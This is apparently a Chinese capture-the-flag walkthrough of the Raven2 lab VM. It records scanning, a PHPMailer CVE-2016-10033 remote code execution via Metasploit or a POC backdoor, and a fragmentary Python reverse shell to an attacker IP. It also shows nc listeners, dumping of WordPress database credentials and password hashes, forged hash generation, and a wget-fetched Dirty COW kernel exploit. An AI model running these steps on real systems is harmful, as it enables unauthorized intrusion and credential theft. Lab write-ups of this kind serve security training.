# Raven2

# 信息收集

ip`192.168.164.167`

## 端口

![](../../assets/1784890888395-ad78bd9f-e26b-4469-9e0-1c424ffa.png)

### 端口 111 – RPCbind

- **服务功能**：端口映射器，用于将 RPC 程序号映射到 TCP/UDP 端口，供 NFS（网络文件系统）或 NIS 等服务使用。
- **版本信息**：RPCbind 2-4 版本。
- **安全风险**：
- 默认情况下，RPCbind 没有认证机制，攻击者可以远程查询（`rpcinfo -p`）获得所有注册的 RPC 服务。
- 历史上 rpcbind 存在缓冲区溢出漏洞（如 CVE-2017-8779），但该版本可能已修复。
- 主要风险是**信息泄露**：攻击者可通过它找到高编号端口上运行的其他服务（如 NFS 挂载点），若 NFS 配置不当（未限制 IP 或 `no_root_squash`），可能直接导致文件系统被挂载读取。
- **利用方向**：使用 `rpcinfo -p <目标IP>` 查看完整 RPC 列表，检查是否有 NFS（2049）或 mountd 服务暴露。

### 端口 55450 – status (RPC #100024)

- **服务功能**：这是 RPC 的 `rstatd` 或 `status` 服务，用于提供系统状态信息（如启动时间、当前用户数、负载等），通常被 NFS 或 NIS 依赖。
- **安全风险**：本身功能简单，风险较低，但它**证实了 RPC 体系处于活跃状态**。同时，这个端口是动态分配的，下一次重启可能变成别的端口，但 `rpcinfo` 始终能查询到。
- **利用方向**：可通过 `ruser` 或 `ruptime` 类工具查询系统负载，辅助判断系统活跃程度，但直接攻击价值不大。

## 扫目录

扫出一堆目录

### 重点关注wordpress

[http://192.168.164.167/wordpress/wp-content/uploads/2018/11/flag3.png](http://192.168.164.167/wordpress/wp-content/uploads/2018/11/flag3.png)下

![](../../assets/1784892284948-6c0cd5fa-6730-471a-9ee-cf88d3a6.png)

[http://192.168.164.167/wordpress/wp-admin/](http://192.168.164.167/wordpress/wp-admin/) 下是一个登录框

![](../../assets/1784892710396-786debf3-bbcb-472f-b30-a3f39c2a.png)

/wordpress/wp-includes/Text/Diff/Engine 下见shell.php

想到[http://192.168.164.167/wordpress/](http://192.168.164.167/wordpress/) 下有一个查询框，且get传参，想到是否能够文件包含

[http://192.168.164.167/vendor/PATH](http://192.168.164.167/vendor/PATH)下有flag1

```
/var/www/html/vendor/
flag1{a2c1f66d2b8051bd3a5874b5b6e43e21}
```

vendor下很多都是smtp，pop3这些和邮件相关的

manual是使用手册，不用看

总是重定向成raven.local，手动改hosts文件恢复正常，网页也正常

`?s=hell"and 1=2#`博客search界面找注入点

  

  

  

```
t((\\\'192.168.164.151\\\',4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call([\\\"/bin/sh\\\",\\\"-i\>
```

---

wapp插件看

CMS：WordPress 4.8.7

web服务器：Apache 2.4.10

数据库：MySQL

```
IP：     192.168.31.43
端口：   22  80  111  36274
域名：   raven.local
--------------------------------------------------------------------------------------------
路径：
        http://raven.local/vendor/
        http://raven.local/wordpress/
        http://raven.local/manual/
--------------------------------------------------------------------------------------------
邮件：     PHPmailer 5.2.16
cms：      WordPress 4.8.7
数据库：   MySQL
```

# 获取shell

### PHPmailer 5.2.16存在漏洞

**CVE-2016-10033远程代码执行漏洞**

漏洞利用需要的信息：

靶机ip、靶机端口、网站绝对路径、**邮件发送页面**(这里是http://raven.local/contact.php）

```
一、metasploit
1. 先配置信息，具体信息如下
set RHOSTS 192.168.31.43
set TARGETURI /contact.php
set WEB_ROOT /var/www/html
2. run，运行
运行后会在/var/www/html/路径写入一个xxx.php文件，文件内容的作用是反弹shell，文件名是随机的
3. 把文件名复制到浏览器进行访问
http://raven.local/xxx.php
4. 等待几分钟就能得到shell，www权限。
注：【我的电脑操作可以，但是我不确定是否所有人都可以】如果觉得等待时间长可以按Ctrl+C停止等待，使用sessions查看会话可以看到已经生成的sessions，使用sessions 1进入。
二、exploit POC
1. 使用漏洞POC需要先修改POC脚本中的配置信息，和metasploit差不多
把url换成http://raven.local/contact.php
把反弹shell语句中的ip改为自己kali系统的ip，端口8888
把写入后门的路径修改为/var/www/html
写入后门文件的文件名字母数字组合随便写
2. 监听本地端口
nc -lvp 8888
3. 运行POC脚本后会在/var/www/html/路径写入一个xxx.php文件，文件内容的作用是反弹shell，文件名是自己定义（或默认）的。
4. 访问这个xxx.php文件,使得此文件运行，从而反弹shell到本地。
http://raven.local/xxx.php
```

### **wordpress网站漏洞探测**

在网上查阅关于wordpress4.8.7版本可使用的漏洞，找到了几个，但是需要登录后台之后才能利用，而我连用户名都不知道是什么！

转移视线，记得刚开始的时候我使用nmap扫描到22端口是开启状态，并且得到版本号OpenSSH 6.7p1 Debian 5+deb8u4 (protocol 2.0)，所以我搜索此版本存在的漏洞，发现了用户名枚举的漏洞

# 提权

`cat /etc/passwd`发现只有两个正常用户michael，steven

![](../../assets/1784960341038-79da4d8a-882d-48e2-a0d-972cff0e.png)

![](../../assets/1784960247906-3b59bd7b-252c-44df-8b6-8798e291.png)

steven没有正常用户的三个文件，**m有**

`python -c 'import pty; pty.spawn("/bin/bash")'`编译shell

家目录下有flag2.txt

`flag2{6a8ed560f0b5358ecf844108048eb337}`

接着翻一翻文件，收集一下信息

`/var/www/html/wordpress$ cat **wp-config.php**`可以看到mysql的用户名，密码

```
define('DB_NAME', 'wordpress');

/** MySQL database username */
define('DB_USER', 'root');

/** MySQL database password */
define('DB_PASSWORD', 'R@v3nSecurity');
```

这个文件里还有一堆加密过的授权码，不知道是干嘛的

## 看数据库

`mysql -u -p`

```
mysql> show databases;
show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| mysql              |
| performance_schema |
| wordpress          |
+--------------------+
```

wordpress数据库下

wp_users表

![](../../assets/1784961628989-fc109090-1d14-49e3-bce-6689b7c1.png)

```
select user_login,user_pass from wp_users;
+------------+------------------------------------+
| user_login | user_pass                          |
+------------+------------------------------------+
| michael    | $P$BjRvZQ.VQcGZlDeiKToCQd.cPw5XCe0 |
| steven     | $P$B6X3H3ykawf2oHuPsbjQiih5iJXqad. |
+------------+------------------------------------+
```

准备修改密码，由于存在加密，用wordpress的加密算法加密后再更新

```
# 进入可写目录（比如 /tmp）
cd /tmp
# 创建 gen_hash.php
cat > gen_hash.php << 'EOF'
<?php
require_once('/var/www/html/wordpress/wp-includes/class-phpass.php');

$new_password = '123.com';

$hasher = new PasswordHash(8, TRUE);
$hash = $hasher->HashPassword($new_password);
echo "生成的密码哈希: " . $hash . "\n";
?>
EOF
```

执行获取hash

`php gen_hash.php`

文件写入有一些小bug，换成不创建文件的方式

```
php -r "require_once('/var/www/html/wordpress/wp-includes/class-phpass.php'); \$hasher = new PasswordHash(8, TRUE); echo \$hasher->HashPassword('123.com') . \"\n\";"
```

加密结果

`$P$BJFylY7wnlzlO0MrH88mnT/FlaA9TE.` 123.com

改完尝试登录`[http://raven.local/wordpress/wp-admin/](http://raven.local/wordpress/wp-admin/)`

登录成功，同时猜测这也是ssh登录的密码？

查看内核版本看看能不能内核提权

```
www-data@Raven:/var/www/html$ uname -a
uname -a
Linux Raven 3.16.0-6-amd64 #1 SMP Debian 3.16.57-2 (2018-07-14) x86_64 GNU/Linux
```

使用`**Linux Kernel < 3.16.39 (Debian 8 x64) - 'inotify' Local Privilege Escalation**`

ds说这个不太行，换成脏牛

`**wget http://192.168.164.151:8000/dirty.c**`

编译

`gcc -pthread dirty.c -o dirty -lcrypt`

```
Done! Check /etc/passwd to see if the new user was created.
You can log in with the username 'toor' and the password 'root'.
```

脏牛搞完没有成功，并没有再passwd写入新用户

**实践之后内核提权应该是不可行的**

## 教程使用mysql漏洞提权
